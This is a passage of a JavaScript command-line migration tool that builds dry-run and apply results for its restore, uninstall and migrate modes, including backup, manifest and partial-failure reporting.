        plan_id: result.plan_id,
        summary: `Restore APPLIED for backup ${result.backup_id}: ${result.applied_changes.length} file(s) restored.`,
        applied_changes: result.applied_changes,
        backup_of_restore: result.backup_of_restore,
        backup_dir: result.backup_dir,
        manifest_path: result.manifest_path,
      };
      return { exitCode: 0, stdout: renderMigrationOutput(envelope, options) };
    }

    if (options.uninstall) {
      if (!options.apply) {
        const plan = buildUninstallPlan(options);
        const envelope = {
          ok: true,
          mode: 'uninstall-dry-run',
          has_manifest: plan.has_manifest,
          plan_id: plan.plan_id,
          summary: formatUninstallSummary('uninstall-dry-run', plan, null, options),
          planned_changes: plan.planned_changes,
          skipped_modified_files: plan.operations.skipped_modified_files,
          skipped_json_files: plan.operations.skipped_json_files,
          compatibility_warnings: plan.compatibility_warnings,
          manifest_path: plan.paths.manifestPath,
          next_command: plan.has_manifest ? buildNextCommand(options, plan.plan_id, true) : null,
        };
        if (options.json) {
          envelope.operations = publicPlanOperations(plan.operations);
        }
        return { exitCode: 0, stdout: renderMigrationOutput(envelope, options) };
      }

      const result = applyUninstallPlan(options);
      if (!result.ok) {
        const failure = {
          ok: false,
          mode: 'uninstall-apply',
          error: result.error,
          expected_plan_id: result.expected_plan_id,
          provided_plan_id: result.provided_plan_id,
          summary: result.error,
        };
        if (result.apply_state === 'partial') {
          failure.apply_state = 'partial';
          failure.applied_changes = result.applied_changes;
          failure.removed_dirs = result.removed_dirs;
          failure.backup_dir = result.backup_dir;
        } else if (result.plan) {
          failure.plan_id = result.plan.plan_id;
          failure.current_plan_summary = formatUninstallSummary('uninstall-dry-run', result.plan, null, options);
          failure.next_command = buildNextCommand(options, result.plan.plan_id, true);
        }
        return {
          exitCode: result.exitCode,
          stdout: renderMigrationOutput(failure, options),
        };
      }

      const envelope = {
        ok: true,
        mode: 'uninstall-apply',
        has_manifest: result.plan.has_manifest,
        plan_id: result.plan.plan_id,
        summary: formatUninstallSummary('uninstall-apply', result.plan, result, options),
        applied_changes: result.applied_changes,
        removed_dirs: result.removed_dirs || [],
        restored_files: result.restored_files || [],
        manual_restores: result.manual_restores || [],
        skipped_modified_files: result.plan.operations.skipped_modified_files,
        skipped_json_files: result.plan.operations.skipped_json_files,
        compatibility_warnings: result.plan.compatibility_warnings,
        backup_dir: result.backup_dir,
        manifest_path: result.plan.paths.manifestPath,
      };
      if (options.json) {
        envelope.operations = publicPlanOperations(result.plan.operations);
      }
      return { exitCode: 0, stdout: renderMigrationOutput(envelope, options) };
    }

    // Standard migrate flow (dry-run by default)
    if (!options.apply) {
      const plan = buildMigrationPlan(options);
      const envelope = {
        ok: true,
        mode: 'dry-run',
        agents_mode: plan.agents_mode,
        apply_permissions: plan.apply_permissions,
        use_native_import: plan.use_native_import,
        plan_id: plan.plan_id,
        summary: formatMigrateSummary('dry-run', plan, null, options),
        planned_changes: plan.planned_changes,
        unchanged: plan.unchanged,
        compatibility_warnings: plan.compatibility_warnings,
        you_check: plan.you_check,
        stays_behind: plan.stays_behind,
        skipped_denied: plan.skipped_denied,
        parity_matrix: plan.parity_matrix,
        manifest_path: plan.paths.manifestPath,
        next_command: plan.planned_changes.length > 0 ? buildNextCommand(options, plan.plan_id, false) : null,
      };
      if (options.json) {
        envelope.operations = publicPlanOperations(plan.operations);
        envelope.exclude_list = plan.exclude_list;
        envelope.paths = plan.paths;
      }
      return { exitCode: 0, stdout: renderMigrationOutput(envelope, options) };
    }

    const result = applyMigrationPlan(options);
    if (!result.ok) {
      const failure = {
        ok: false,
        mode: 'apply',
        error: result.error,
        expected_plan_id: result.expected_plan_id,
        provided_plan_id: result.provided_plan_id,
        summary: result.error,
      };
      if (result.apply_state === 'partial') {
        failure.apply_state = 'partial';
        failure.applied_changes = result.applied_changes;
        failure.backup_dir = result.backup_dir;
      } else if (result.plan) {
        failure.plan_id = result.plan.plan_id;
        failure.current_plan_summary = formatMigrateSummary('dry-run', result.plan, null, options);
        failure.next_command = result.plan.planned_changes.length > 0
          ? buildNextCommand(options, result.plan.plan_id, false)
          : null;
      }
      return {
        exitCode: result.exitCode,
        stdout: renderMigrationOutput(failure, options),
      };
    }

    const envelope = {
      ok: true,
      mode: 'apply',
      agents_mode: result.plan.agents_mode,
      apply_permissions: result.plan.apply_permissions,
      use_native_import: result.plan.use_native_import,
      plan_id: result.plan.plan_id,
      summary: formatMigrateSummary('apply', result.plan, result, options),
      applied_changes: result.applied_changes,
      unchanged: result.plan.unchanged,
      compatibility_warnings: result.plan.compatibility_warnings,
      you_check: result.plan.you_check,
      stays_behind: result.plan.stays_behind,
      skipped_denied: result.plan.skipped_denied,
      parity_matrix: result.plan.parity_matrix,
      backup_dir: result.backup_dir,
      manifest_path: result.plan.paths.manifestPath,
      uninstall_command: buildNextCommand(options, null, true),
    };
    if (options.json) {
      envelope.operations = publicPlanOperations(result.plan.operations);
      envelope.exclude_list = result.plan.exclude_list;
      envelope.paths = result.plan.paths;
    }
    return { exitCode: 0, stdout: renderMigrationOutput(envelope, options) };
  } catch (err) {
    const message = err instanceof Error ? err.message : String(err);
    return {
      exitCode: 1,
      stdout: renderMigrationOutput({ ok: false, error: message, summary: `Migration error: ${message}` }, options),
    };
  }
}

if (isMainModule()) {
  const { exitCode, stdout } = runMigrate(process.argv.slice(2));
  process.stdout.write(stdout);
  process.exitCode = exitCode;
}
